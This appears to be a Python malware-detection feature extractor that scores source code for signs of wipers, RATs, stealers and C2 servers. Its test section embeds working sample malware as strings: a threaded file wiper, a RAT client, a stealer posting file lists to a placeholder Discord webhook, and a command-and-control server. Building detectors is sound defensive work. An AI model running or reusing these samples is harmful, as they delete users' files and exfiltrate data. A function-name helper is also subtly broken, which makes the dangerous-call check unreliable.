import ast
import re
import math
import base64
from collections import Counter
from typing import Dict, Any

class PythonMalwareFeatureExtractor:
    """
    MERGED FEATURE EXTRACTOR - 95+ Features
    Combines your original 40 context-aware features + 55+ new malware-specific features
    
    Detects:
    - Wiperware (mass file deletion, threading)
    - RATs (socket operations, system reconnaissance)
    - Data stealers (Windows API abuse, webhook exfiltration)
    - C2 servers (socket binding, multi-threading)
    """
    
    def __init__(self):
        # TRULY DANGEROUS (always suspicious)
        self.truly_dangerous = {
            'exec', 'eval', 'compile', '__import__'
        }
        
        # CONTEXTUAL (depends on usage)
        self.contextual_imports = {
            'os', 'subprocess', 'socket', 'requests', 'urllib',
            'base64', 'pickle', 'marshal', 'ctypes'
        }
        
        # SAFE (never suspicious)
        self.safe_imports = {
            'sys', 'json', 'datetime', 'time', 'math', 'random',
            'collections', 'pathlib', 'argparse', 'logging',
            're', 'string', 'itertools', 'functools', 'typing',
            'pandas', 'numpy', 'matplotlib', 'seaborn', 'scipy',
            'sklearn', 'tensorflow', 'torch', 'flask', 'django',
            'fastapi', 'sqlalchemy', 'pytest', 'unittest'
        }
        
        # NEW: Windows API indicators
        self.windows_api_modules = {
            'ctypes', 'win32api', 'win32con', 'win32gui', 'win32file',
            'win32event', 'win32process', 'winreg', 'pywin32'
        }
        
        # NEW: System reconnaissance modules
        self.recon_modules = {
            'psutil', 'platform', 'wmi', 'getpass', 'pwd', 'grp'
        }
        
        # NEW: Persistence mechanisms
        self.persistence_indicators = {
            'win32serviceutil', 'schedule', 'crontab', 'pythoncom'
        }
    
    def extract_features(self, source_code: str) -> Dict[str, Any]:
        """Extract comprehensive context-aware features"""
        features = {}
        
        try:
            tree = ast.parse(source_code)
            
            # ========== ORIGINAL 40 FEATURES (PRESERVED) ==========
            # Basic metrics
            features.update(self._extract_basic_metrics(source_code))
            
            # ORIGINAL: Context-aware import analysis
            features.update(self._context_aware_imports(tree, source_code))
            
            # ORIGINAL: Function analysis with context
            features.update(self._context_aware_functions(tree, source_code))
            
            # ORIGINAL: String analysis
            features.update(self._analyze_strings(tree))
            
            # ORIGINAL: Control flow
            features.update(self._analyze_control_flow(tree))
            
            # ORIGINAL: Entropy
            features.update(self._calculate_entropy(source_code))
            
            # ORIGINAL: Pattern detection
            features.update(self._improved_pattern_detection(source_code, tree))
            
            # ORIGINAL: RISK SCORING
            features.update(self._calculate_risk_score(features, source_code))
            
            # ========== NEW 55+ FEATURES (ADDED) ==========
            # NEW: Windows API detection
            features.update(self._detect_windows_api_abuse(tree, source_code))
            
            # NEW: Enhanced network operations
            features.update(self._analyze_network_operations(tree, source_code))
            
            # NEW: Enhanced file operations
            features.update(self._analyze_file_operations(tree, source_code))
            
            # NEW: Threading & concurrency
            features.update(self._analyze_threading(tree, source_code))
            
            # NEW: Enhanced obfuscation
            features.update(self._analyze_obfuscation(tree, source_code))
            
            # NEW: System reconnaissance
            features.update(self._analyze_system_recon(tree, source_code))
            
            # NEW: Persistence mechanisms
            features.update(self._analyze_persistence(tree, source_code))
            
            # NEW: Data exfiltration
            features.update(self._analyze_exfiltration(tree, source_code))
            
            # NEW: Advanced threat patterns
            features.update(self._detect_advanced_threats(tree, source_code))
            
        except SyntaxError:
            features['syntax_error'] = True
            features['risk_score'] = 0.8  # Syntax errors are suspicious
        
        return features
    
    # ==================== ORIGINAL FEATURES (PRESERVED) ====================
    
    def _extract_basic_metrics(self, source_code: str) -> Dict[str, Any]:
        """ORIGINAL: Basic code metrics"""
        lines = source_code.split('\n')
        non_empty = [l for l in lines if l.strip()]
        comments = [l for l in lines if l.strip().startswith('#')]
        
        return {
            'total_lines': len(lines),
            'non_empty_lines': len(non_empty),
            'comment_lines': len(comments),
            'avg_line_length': sum(len(l) for l in lines) / len(lines) if lines else 0,
        }
    
    def _context_aware_imports(self, tree: ast.AST, source_code: str) -> Dict[str, Any]:
        """
        ORIGINAL: Context-aware import analysis
        Considers WHY imports are used, not just that they exist
        """
        imports = set()
        
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                for name in node.names:
                    imports.add(name.name.split('.')[0])
            elif isinstance(node, ast.ImportFrom):
                if node.module:
                    imports.add(node.module.split('.')[0])
        
        # Categorize imports
        truly_dangerous_count = len(imports.intersection(self.truly_dangerous))
        contextual_count = len(imports.intersection(self.contextual_imports))
        safe_count = len(imports.intersection(self.safe_imports))
        
        # Calculate legitimacy ratio
        total = len(imports)
        if total == 0:
            legitimacy_ratio = 1.0
        else:
            legitimacy_ratio = safe_count / total
        
        return {
            'total_imports': total,
            'truly_dangerous_imports': truly_dangerous_count,
            'contextual_imports': contextual_count,
            'safe_imports': safe_count,
            'legitimacy_ratio': legitimacy_ratio,
            'has_os': 'os' in imports,
            'has_subprocess': 'subprocess' in imports,
            'has_socket': 'socket' in imports,
            'has_base64': 'base64' in imports,
            'has_requests': 'requests' in imports,
        }
    
    def _context_aware_functions(self, tree: ast.AST, source_code: str) -> Dict[str, Any]:
        """
        ORIGINAL: Analyze function calls with context
        shell=True is more suspicious than just subprocess
        """
        dangerous_calls = []
        
        for node in ast.walk(tree):
            if isinstance(node, ast.Call):
                func_name = self._get_function_name(node)
                
                # Check for truly dangerous calls
                if func_name in self.truly_dangerous:
                    dangerous_calls.append(func_name)
        
        # Check for subprocess with shell=True (MORE suspicious)
        shell_true_count = len(re.findall(r'subprocess\.(run|call|Popen)\([^)]*shell\s*=\s*True', source_code))
        
        # Check for encode/decode patterns (LESS suspicious if alone)
        encoding_count = len(re.findall(r'\.(encode|decode)\(', source_code))
        
        return {
            'dangerous_function_calls': len(dangerous_calls),
            'has_exec': 'exec' in dangerous_calls,
            'has_eval': 'eval' in dangerous_calls,
            'subprocess_shell_true': shell_true_count,
            'encoding_operations': encoding_count,
        }
    
    def _analyze_strings(self, tree: ast.AST) -> Dict[str, Any]:
        """ORIGINAL: Analyze strings for obfuscation"""
        strings = []
        
        for node in ast.walk(tree):
            if isinstance(node, ast.Str):
                strings.append(node.s)
            elif isinstance(node, ast.Constant) and isinstance(node.value, str):
                strings.append(node.value)
        
        # Count base64-like strings
        base64_count = 0
        for s in strings:
            if len(s) > 20 and re.match(r'^[A-Za-z0-9+/]+=*$', s):
                try:
                    base64.b64decode(s)
                    base64_count += 1
                except:
                    pass
        
        # High entropy strings
        high_entropy = len([s for s in strings if len(s) > 10 and self._calculate_string_entropy(s) > 5.0])
        
        return {
            'total_strings': len(strings),
            'base64_like_strings': base64_count,
            'high_entropy_strings': high_entropy,
        }
    
    def _analyze_control_flow(self, tree: ast.AST) -> Dict[str, Any]:
        """ORIGINAL: Analyze code structure"""
        loops = sum(1 for _ in ast.walk(tree) if isinstance(_, (ast.For, ast.While)))
        conditions = sum(1 for _ in ast.walk(tree) if isinstance(_, ast.If))
        functions = sum(1 for _ in ast.walk(tree) if isinstance(_, ast.FunctionDef))
        classes = sum(1 for _ in ast.walk(tree) if isinstance(_, ast.ClassDef))
        
        return {
            'loop_count': loops,
            'condition_count': conditions,
            'function_def_count': functions,
            'class_def_count': classes,
            'cyclomatic_complexity': 1 + conditions + loops,
        }
    
    def _calculate_entropy(self, source_code: str) -> Dict[str, Any]:
        """ORIGINAL: Calculate code entropy"""
        char_entropy = self._calculate_string_entropy(source_code)
        
        return {
            'char_entropy': char_entropy,
            'is_high_entropy': char_entropy > 5.0,
        }
    
    def _calculate_string_entropy(self, s: str) -> float:
        """ORIGINAL: Shannon entropy"""
        if not s:
            return 0
        
        char_counts = Counter(s)
        total = len(s)
        entropy = 0
        
        for count in char_counts.values():
            prob = count / total
            if prob > 0:
                entropy -= prob * math.log2(prob)
        
        return entropy
    
    def _improved_pattern_detection(self, source_code: str, tree: ast.AST) -> Dict[str, Any]:
        """
        ORIGINAL: Look for COMBINATIONS of patterns
        Single pattern = OK, Multiple = Suspicious
        """
        
        # Count patterns
        url_count = len(re.findall(r'https?://[^\s<>"{}|\\^`\[\]]+', source_code))
        ip_count = len(re.findall(r'\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b', source_code))
        
        # Obfuscation indicators
        obfuscation_score = 0
        obfuscation_score += len(re.findall(r'\\x[0-9a-f]{2}', source_code)) * 2  # Hex
        obfuscation_score += len(re.findall(r'chr\(\d+\)', source_code)) * 1.5  # Chr
        obfuscation_score += len(re.findall(r'\\[0-7]{3}', source_code))  # Octal
        
        # Dynamic execution
        dynamic_exec = len(re.findall(r'(exec\(|eval\(|compile\()', source_code))
        
        return {
            'url_count': url_count,
            'ip_count': ip_count,
            'obfuscation_score': obfuscation_score,
            'dynamic_exec_patterns_count': dynamic_exec,
        }
    
    def _calculate_risk_score(self, features: Dict, source_code: str) -> Dict[str, Any]:
        """
        ORIGINAL: Calculate overall risk score
        Combines multiple indicators intelligently
        """
        
        risk_points = 0
        max_points = 100
        
        # CRITICAL FACTORS (HIGH WEIGHT)
        if features.get('dangerous_function_calls', 0) > 0:
            risk_points += 30  # exec/eval is VERY bad
        
        if features.get('subprocess_shell_true', 0) > 0:
            risk_points += 20  # shell=True is dangerous
        
        if features.get('obfuscation_score', 0) > 10:
            risk_points += 20  # Heavy obfuscation
        
        # MEDIUM FACTORS
        if features.get('base64_like_strings', 0) > 2:
            risk_points += 10  # Multiple base64 strings
        
        if features.get('dynamic_exec_patterns_count', 0) > 1:
            risk_points += 10
        
        # LOW FACTORS (alone = not suspicious)
        if features.get('contextual_imports', 0) > 3 and features.get('safe_imports', 0) == 0:
            risk_points += 5  # ONLY dangerous imports, no safe ones
        
        # POSITIVE INDICATORS (reduce risk)
        if features.get('legitimacy_ratio', 0) > 0.5:
            risk_points -= 10  # More safe imports than suspicious
        
        if features.get('function_def_count', 0) > 3:
            risk_points -= 5  # Well-structured code
        
        if features.get('comment_lines', 0) > features.get('total_lines', 1) * 0.1:
            risk_points -= 5  # Well-documented code
        
        # Calculate final score (0.0 to 1.0)
        final_score = max(0, min(100, risk_points)) / 100
        
        return {
            'risk_score': final_score,
            'risk_points': risk_points,
            'suspicious_imports_count': features.get('contextual_imports', 0),  # For compatibility
            'system_function_calls': features.get('subprocess_shell_true', 0),  # For compatibility
            'network_function_calls': features.get('url_count', 0) + features.get('ip_count', 0),  # For compatibility
            'encoding_patterns_count': features.get('encoding_operations', 0),  # For compatibility
        }
    
    # ==================== NEW FEATURES (ADDED) ====================
    
    def _detect_windows_api_abuse(self, tree: ast.AST, source_code: str) -> Dict[str, Any]:
        """NEW: Detect Windows API abuse patterns (8 features)"""
        
        # Ctypes usage patterns
        ctypes_windll = len(re.findall(r'ctypes\.windll', source_code))
        ctypes_cdll = len(re.findall(r'ctypes\.cdll', source_code))
        
        # Specific dangerous Windows APIs
        block_input = len(re.findall(r'BlockInput|SetWindowsHookEx', source_code, re.IGNORECASE))
        show_window = len(re.findall(r'ShowWindow|SetWindowPos', source_code, re.IGNORECASE))
        virtual_alloc = len(re.findall(r'VirtualAlloc|VirtualProtect', source_code, re.IGNORECASE))
        create_remote_thread = len(re.findall(r'CreateRemoteThread|QueueUserAPC', source_code, re.IGNORECASE))
        
        # Win32 GUI manipulation
        win32gui_usage = len(re.findall(r'win32gui\.(ShowWindow|SetForegroundWindow|GetForegroundWindow)', source_code))
        
        # Registry access
        registry_access = len(re.findall(r'(winreg\.|OpenKey|CreateKey|SetValueEx)', source_code))
        
        return {
            'ctypes_windll_usage': ctypes_windll,
            'ctypes_cdll_usage': ctypes_cdll,
            'input_blocking_api': block_input,
            'window_manipulation_api': show_window,
            'memory_manipulation_api': virtual_alloc,
            'code_injection_api': create_remote_thread,
            'win32gui_usage': win32gui_usage,
            'registry_access': registry_access,
        }
    
    def _analyze_network_operations(self, tree: ast.AST, source_code: str) -> Dict[str, Any]:
        """NEW: Enhanced network operations (10 features)"""
        
        # Socket operations
        socket_create = len(re.findall(r'socket\.socket\(', source_code))
        socket_bind = len(re.findall(r'\.bind\(', source_code))
        socket_listen = len(re.findall(r'\.listen\(', source_code))
        socket_connect = len(re.findall(r'\.connect\(', source_code))
        socket_accept = len(re.findall(r'\.accept\(', source_code))
        
        # HTTP operations
        requests_post = len(re.findall(r'requests\.(post|put)\(', source_code))
        requests_get = len(re.findall(r'requests\.(get|head)\(', source_code))
        
        # Webhook patterns (CRITICAL for data stealers)
        webhook_patterns = len(re.findall(r'(discord\.com/api/webhooks|webhook)', source_code, re.IGNORECASE))
        
        # C2 configuration patterns
        config_files = len(re.findall(r'(config\.json|config\.ini|\.env)', source_code))
        
        # Calculate network threat score
        c2_indicators = socket_bind + socket_listen + socket_accept
        
        return {
            'socket_creation': socket_create,
            'socket_bind_operations': socket_bind,
            'socket_listen_operations': socket_listen,
            'socket_connect_operations': socket_connect,
            'socket_accept_operations': socket_accept,
            'http_post_operations': requests_post,
            'http_get_operations': requests_get,
            'webhook_indicators': webhook_patterns,
            'config_file_references': config_files,
            'c2_server_indicators': c2_indicators,
        }
    
    def _analyze_file_operations(self, tree: ast.AST, source_code: str) -> Dict[str, Any]:
        """NEW: Enhanced file operations (8 features)"""
        
        # File deletion (CRITICAL for wiperware)
        os_remove = len(re.findall(r'os\.(remove|unlink)\(', source_code))
        shutil_rmtree = len(re.findall(r'shutil\.rmtree\(', source_code))
        
        # Mass file operations
        os_walk = len(re.findall(r'os\.walk\(', source_code))
        glob_usage = len(re.findall(r'glob\.glob\(', source_code))
        
        # Drive enumeration
        drive_letters = len(re.findall(r'[A-Z]:\\\\|[A-Z]:', source_code))
        
        # File reading/writing
        file_open = len(re.findall(r'open\([^)]+["\'][rwa]', source_code))
        
        # Encryption indicators
        encryption_libs = int('Crypto' in source_code or 'cryptography' in source_code or 'Fernet' in source_code)
        
        # Mass file risk (combination)
        mass_file_risk = int((os_remove > 0 or shutil_rmtree > 0) and os_walk > 0)
        
        return {
            'file_deletion_ops': os_remove,
            'recursive_deletion': shutil_rmtree,
            'directory_traversal': os_walk,
            'glob_pattern_matching': glob_usage,
            'drive_enumeration': drive_letters,
            'file_open_count': file_open,
            'encryption_library_usage': encryption_libs,
            'mass_file_risk': mass_file_risk,
        }
    
    def _analyze_threading(self, tree: ast.AST, source_code: str) -> Dict[str, Any]:
        """NEW: Threading patterns (5 features)"""
        
        # Threading usage (CRITICAL for RATs and C2)
        thread_creation = len(re.findall(r'threading\.Thread\(', source_code))
        thread_start = len(re.findall(r'\.start\(\)', source_code))
        
        # Multiprocessing
        process_creation = len(re.findall(r'multiprocessing\.Process\(', source_code))
        
        # Daemon threads (persistent background operations)
        daemon_threads = len(re.findall(r'daemon\s*=\s*True', source_code))
        
        # Threading with network/file ops (VERY suspicious)
        threading_risk = int(thread_creation > 0 and (source_code.count('socket') > 0 or source_code.count('os.remove') > 0))
        
        return {
            'thread_creation_count': thread_creation,
            'thread_start_count': thread_start,
            'process_creation_count': process_creation,
            'daemon_thread_usage': daemon_threads,
            'threading_with_malicious_ops': threading_risk,
        }
    
    def _analyze_obfuscation(self, tree: ast.AST, source_code: str) -> Dict[str, Any]:
        """NEW: Enhanced obfuscation techniques (8 features)"""
        
        # Encoding patterns
        base64_encode = len(re.findall(r'base64\.(b64encode|urlsafe_b64encode)', source_code))
        base64_decode = len(re.findall(r'base64\.(b64decode|urlsafe_b64decode)', source_code))
        
        # String obfuscation
        hex_strings = len(re.findall(r'\\x[0-9a-fA-F]{2}', source_code))
        chr_usage = len(re.findall(r'chr\(\d+\)', source_code))
        ord_usage = len(re.findall(r'ord\(', source_code))
        
        # Compression (can hide malicious code)
        compression = int('zlib' in source_code or 'gzip' in source_code or 'bz2' in source_code)
        
        # Encoded strings (base64-like)
        potential_base64 = len(re.findall(r'["\'][A-Za-z0-9+/]{20,}={0,2}["\']', source_code))
        
        # Unicode obfuscation
        unicode_escape = len(re.findall(r'\\u[0-9a-fA-F]{4}', source_code))
        
        return {
            'base64_encode_count': base64_encode,
            'base64_decode_count': base64_decode,
            'hex_escape_sequences': hex_strings,
            'chr_obfuscation': chr_usage,
            'ord_usage': ord_usage,
            'compression_usage': compression,
            'potential_encoded_strings': potential_base64,
            'unicode_escape_sequences': unicode_escape,
        }
    
    def _analyze_system_recon(self, tree: ast.AST, source_code: str) -> Dict[str, Any]:
        """NEW: System reconnaissance (7 features)"""
        
        # System information gathering (CRITICAL for RATs)
        platform_usage = len(re.findall(r'platform\.(system|node|processor|machine|platform)', source_code))
        getpass_user = len(re.findall(r'getpass\.(getuser|getpass)', source_code))
        
        # Process information
        psutil_usage = len(re.findall(r'psutil\.(process_iter|cpu_percent|virtual_memory|disk_usage)', source_code))
        
        # Environment variables
        env_access = len(re.findall(r'os\.environ|os\.getenv', source_code))
        
        # System paths
        system_paths = len(re.findall(r'(APPDATA|TEMP|USERPROFILE|HOME|SystemRoot)', source_code, re.IGNORECASE))
        
        # Privilege checks
        privilege_check = len(re.findall(r'(isadmin|geteuid|getuid|IsUserAnAdmin)', source_code, re.IGNORECASE))
        
        return {
            'platform_info_gathering': platform_usage,
            'user_info_gathering': getpass_user,
            'psutil_system_monitoring': psutil_usage,
            'environment_var_access': env_access,
            'system_path_references': system_paths,
            'privilege_escalation_check': privilege_check,
            'total_recon_score': platform_usage + getpass_user + psutil_usage + env_access,
        }
    
    def _analyze_persistence(self, tree: ast.AST, source_code: str) -> Dict[str, Any]:
        """NEW: Persistence mechanisms (5 features)"""
        
        # Registry manipulation (Windows persistence)
        registry_modify = len(re.findall(r'(SetValueEx|CreateKey|Run|RunOnce)', source_code, re.IGNORECASE))
        
        # Startup folder
        startup_folder = len(re.findall(r'(Startup|Start Menu)', source_code, re.IGNORECASE))
        
        # Scheduled tasks
        scheduled_task = len(re.findall(r'(schtasks|schedule|cron)', source_code, re.IGNORECASE))
        
        # Service creation
        service_creation = len(re.findall(r'(CreateService|win32service)', source_code, re.IGNORECASE))
        
        # Autorun mechanisms
        autorun = int(registry_modify > 0 or startup_folder > 0 or scheduled_task > 0)
        
        return {
            'registry_persistence': registry_modify,
            'startup_folder_access': startup_folder,
            'scheduled_task_usage': scheduled_task,
            'service_creation': service_creation,
            'persistence_mechanism_present': autorun,
        }
    
    def _analyze_exfiltration(self, tree: ast.AST, source_code: str) -> Dict[str, Any]:
        """NEW: Data exfiltration patterns (6 features)"""
        
        # Discord webhooks (CRITICAL for data stealers)
        discord_webhook = len(re.findall(r'discord(app)?\.com/api/webhooks', source_code, re.IGNORECASE))
        
        # External POST requests with data
        post_with_files = len(re.findall(r'requests\.post\([^)]*files\s*=', source_code))
        post_with_data = len(re.findall(r'requests\.post\([^)]*data\s*=', source_code))
        
        # FTP operations
        ftp_operations = len(re.findall(r'(ftplib|paramiko|scp)', source_code))
        
        # Email sending
        email_sending = len(re.findall(r'(smtplib|send_message|sendmail)', source_code))
        
        # Exfiltration risk score
        exfil_risk = int(discord_webhook > 0 or (post_with_files > 0 and post_with_data > 0))
        
        return {
            'discord_webhook_exfil': discord_webhook,
            'http_post_with_files': post_with_files,
            'http_post_with_data': post_with_data,
            'ftp_operations': ftp_operations,
            'email_exfiltration': email_sending,
            'data_exfiltration_risk': exfil_risk,
        }
    
    def _detect_advanced_threats(self, tree: ast.AST, source_code: str) -> Dict[str, Any]:
        """NEW: Advanced threat patterns (5 features)"""
        
        # Anti-debugging
        anti_debug = len(re.findall(r'(debugger|IsDebuggerPresent|ptrace)', source_code, re.IGNORECASE))
        
        # Anti-VM
        anti_vm = len(re.findall(r'(VMware|VirtualBox|VBOX|QEMU|Hyper-V)', source_code, re.IGNORECASE))
        
        # Keylogging
        keylogging = len(re.findall(r'(keyboard|pynput|KeyboardListener|GetAsyncKeyState)', source_code))
        
        # Screenshot capture
        screenshot = len(re.findall(r'(ImageGrab|screenshot|mss|pyautogui)', source_code))
        
        # Clipboard access
        clipboard = len(re.findall(r'(pyperclip|clipboard|win32clipboard)', source_code))
        
        return {
            'anti_debugging_techniques': anti_debug,
            'anti_vm_techniques': anti_vm,
            'keylogging_indicators': keylogging,
            'screenshot_capture': screenshot,
            'clipboard_access': clipboard,
        }
    
    def _get_function_name(self, node: ast.Call) -> str:
        """Extract function name from Call node"""
        if isinstance(node, ast.Name):
            return node.id
        elif isinstance(node, ast.Attribute):
            return node.attr
        return None


# ==================== TESTING SECTION ====================
if __name__ == "__main__":
    extractor = PythonMalwareFeatureExtractor()
    
    print("="*80)
    print("MERGED FEATURE EXTRACTOR - TESTING ALL 4 MALWARE TYPES")
    print("="*80)
    print()
    
    # Test 1: Windows Wiperware
    print("TEST 1: Windows Wiperware")
    print("-"*80)
    wiperware = """
import os
import threading
import getpass

def wipe_files():
    user = getpass.getuser()
    for root, dirs, files in os.walk(f'C:\\\\Users\\\\{user}'):
        for file in files:
            try:
                os.remove(os.path.join(root, file))
            except:
                pass

threads = []
for i in range(5):
    t = threading.Thread(target=wipe_files)
    t.start()
    threads.append(t)
"""
    
    features = extractor.extract_features(wiperware)
    print(f"ORIGINAL FEATURES:")
    print(f"  • Risk Score: {features.get('risk_score', 0):.2%}")
    print(f"  • Has OS: {features.get('has_os', 0)}")
    print(f"  • Legitimacy Ratio: {features.get('legitimacy_ratio', 0):.2f}")
    print(f"NEW FEATURES:")
    print(f"  • File Deletion Ops: {features.get('file_deletion_ops', 0)}")
    print(f"  • Directory Traversal: {features.get('directory_traversal', 0)}")
    print(f"  • Thread Creation: {features.get('thread_creation_count', 0)}")
    print(f"  • User Info Gathering: {features.get('user_info_gathering', 0)}")
    print(f"  • Mass File Risk: {features.get('mass_file_risk', 0)}")
    print(f"  • Threading with Malicious Ops: {features.get('threading_with_malicious_ops', 0)}")
    print()
    
    # Test 2: RAT (Remote Access Trojan)
    print("TEST 2: RAT (Remote Access Trojan)")
    print("-"*80)
    rat = """
import socket
import psutil
import json
import platform

with open('config.json') as f:
    config = json.load(f)

client = socket.socket()
client.connect((config['c2_server'], config['port']))

sys_info = {
    'os': platform.system(),
    'cpu': psutil.cpu_percent(),
    'user': platform.node()
}

client.send(json.dumps(sys_info).encode())
"""
    
    features = extractor.extract_features(rat)
    print(f"ORIGINAL FEATURES:")
    print(f"  • Risk Score: {features.get('risk_score', 0):.2%}")
    print(f"  • Has Socket: {features.get('has_socket', 0)}")
    print(f"  • Encoding Operations: {features.get('encoding_operations', 0)}")
    print(f"NEW FEATURES:")
    print(f"  • Socket Creation: {features.get('socket_creation', 0)}")
    print(f"  • Socket Connect: {features.get('socket_connect_operations', 0)}")
    print(f"  • Platform Info Gathering: {features.get('platform_info_gathering', 0)}")
    print(f"  • Psutil System Monitoring: {features.get('psutil_system_monitoring', 0)}")
    print(f"  • Config File References: {features.get('config_file_references', 0)}")
    print(f"  • Total Recon Score: {features.get('total_recon_score', 0)}")
    print()
    
    # Test 3: Data Stealer
    print("TEST 3: Advanced Data Stealer")
    print("-"*80)
    stealer = """
import ctypes
import win32gui
import requests
import os

WEBHOOK_URL = "https://discord.com/api/webhooks/123456/abcdef"

# Block user input
ctypes.windll.user32.BlockInput(True)

# Hide window
hwnd = win32gui.GetForegroundWindow()
win32gui.ShowWindow(hwnd, 0)

# Steal files from all drives
stolen_data = []
for drive in ['C:', 'D:', 'E:']:
    for root, dirs, files in os.walk(drive):
        for file in files:
            if file.endswith(('.txt', '.pdf', '.docx')):
                stolen_data.append(os.path.join(root, file))

# Exfiltrate via Discord webhook
requests.post(WEBHOOK_URL, json={'files': stolen_data})

ctypes.windll.user32.BlockInput(False)
"""
    
    features = extractor.extract_features(stealer)
    print(f"ORIGINAL FEATURES:")
    print(f"  • Risk Score: {features.get('risk_score', 0):.2%}")
    print(f"  • Has Requests: {features.get('has_requests', 0)}")
    print(f"  • URL Count: {features.get('url_count', 0)}")
    print(f"NEW FEATURES:")
    print(f"  • Ctypes Windll Usage: {features.get('ctypes_windll_usage', 0)}")
    print(f"  • Input Blocking API: {features.get('input_blocking_api', 0)}")
    print(f"  • Window Manipulation API: {features.get('window_manipulation_api', 0)}")
    print(f"  • Win32GUI Usage: {features.get('win32gui_usage', 0)}")
    print(f"  • Discord Webhook Exfil: {features.get('discord_webhook_exfil', 0)}")
    print(f"  • Drive Enumeration: {features.get('drive_enumeration', 0)}")
    print(f"  • Directory Traversal: {features.get('directory_traversal', 0)}")
    print(f"  • HTTP POST with Data: {features.get('http_post_with_data', 0)}")
    print()
    
    # Test 4: C2 Server
    print("TEST 4: C2 Server")
    print("-"*80)
    c2_server = """
import socket
import threading

def handle_client(client_socket):
    while True:
        try:
            command = input("Command: ")
            client_socket.send(command.encode())
            response = client_socket.recv(4096)
            print(response.decode())
        except:
            break

server = socket.socket()
server.bind(('0.0.0.0', 4444))
server.listen(5)

print("C2 Server listening...")

while True:
    client, addr = server.accept()
    print(f"Connection from {addr}")
    thread = threading.Thread(target=handle_client, args=(client,))
    thread.daemon = True
    thread.start()
"""
    
    features = extractor.extract_features(c2_server)
    print(f"ORIGINAL FEATURES:")
    print(f"  • Risk Score: {features.get('risk_score', 0):.2%}")
    print(f"  • Has Socket: {features.get('has_socket', 0)}")
    print(f"  • Loop Count: {features.get('loop_count', 0)}")
    print(f"NEW FEATURES:")
    print(f"  • Socket Creation: {features.get('socket_creation', 0)}")
    print(f"  • Socket Bind: {features.get('socket_bind_operations', 0)}")
    print(f"  • Socket Listen: {features.get('socket_listen_operations', 0)}")
    print(f"  • Socket Accept: {features.get('socket_accept_operations', 0)}")
    print(f"  • Thread Creation: {features.get('thread_creation_count', 0)}")
    print(f"  • Daemon Thread Usage: {features.get('daemon_thread_usage', 0)}")
    print(f"  • C2 Server Indicators: {features.get('c2_server_indicators', 0)}")
    print()
    
    # Test 5: Legitimate Code (Should have LOW scores)
    print("TEST 5: Legitimate Web Scraper (Should be LOW RISK)")
    print("-"*80)
    legitimate = """
import requests
import json
import logging

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

def fetch_github_user(username):
    '''Fetch GitHub user information'''
    url = f'https://api.github.com/users/{username}'
    
    try:
        response = requests.get(url)
        response.raise_for_status()
        return response.json()
    except requests.RequestException as e:
        logger.error(f"Error fetching user: {e}")
        return None

if __name__ == "__main__":
    user_data = fetch_github_user('github')
    if user_data:
        print(f"Name: {user_data.get('name')}")
        print(f"Followers: {user_data.get('followers')}")
"""
    
    features = extractor.extract_features(legitimate)
    print(f"ORIGINAL FEATURES:")
    print(f"  • Risk Score: {features.get('risk_score', 0):.2%}")
    print(f"  • Safe Imports: {features.get('safe_imports', 0)}")
    print(f"  • Legitimacy Ratio: {features.get('legitimacy_ratio', 0):.2f}")
    print(f"  • Comment Ratio: {features.get('comment_ratio', 0):.2f}")
    print(f"NEW FEATURES:")
    print(f"  • Socket Creation: {features.get('socket_creation', 0)}")
    print(f"  • File Deletion Ops: {features.get('file_deletion_ops', 0)}")
    print(f"  • Discord Webhook Exfil: {features.get('discord_webhook_exfil', 0)}")
    print(f"  • Threading with Malicious Ops: {features.get('threading_with_malicious_ops', 0)}")
    print()
    
    # Feature Summary
    print("="*80)
    print("FEATURE EXTRACTION SUMMARY")
    print("="*80)
    
    # Count features from legitimate sample
    sample_features = extractor.extract_features(legitimate)
    total_features = len(sample_features)
    
    print(f"Total Features Extracted: {total_features}")
    print()
    print("Feature Categories:")
    print(f"  ORIGINAL FEATURES (40):")
    print(f"    • Basic Metrics: 4 features")
    print(f"    • Import Analysis: 10 features")
    print(f"    • Function Calls: 5 features")
    print(f"    • String Analysis: 3 features")
    print(f"    • Control Flow: 5 features")
    print(f"    • Entropy: 2 features")
    print(f"    • Pattern Detection: 4 features")
    print(f"    • Risk Scoring: 7 features")
    print()
    print(f"  NEW FEATURES (55+):")
    print(f"    • Windows API Detection: 8 features")
    print(f"    • Network Operations: 10 features")
    print(f"    • File Operations: 8 features")
    print(f"    • Threading & Concurrency: 5 features")
    print(f"    • Obfuscation & Encoding: 8 features")
    print(f"    • System Reconnaissance: 7 features")
    print(f"    • Persistence Mechanisms: 5 features")
    print(f"    • Data Exfiltration: 6 features")
    print(f"    • Advanced Threats: 5 features")
    print(f"  {'─'*40}")
    print(f"  TOTAL: {total_features} features")
    print()
    print("✓ All original features preserved!")
    print("✓ 55+ new malware-detection features added!")
    print("✓ Ready for integration into your pipeline!")
    print("="*80)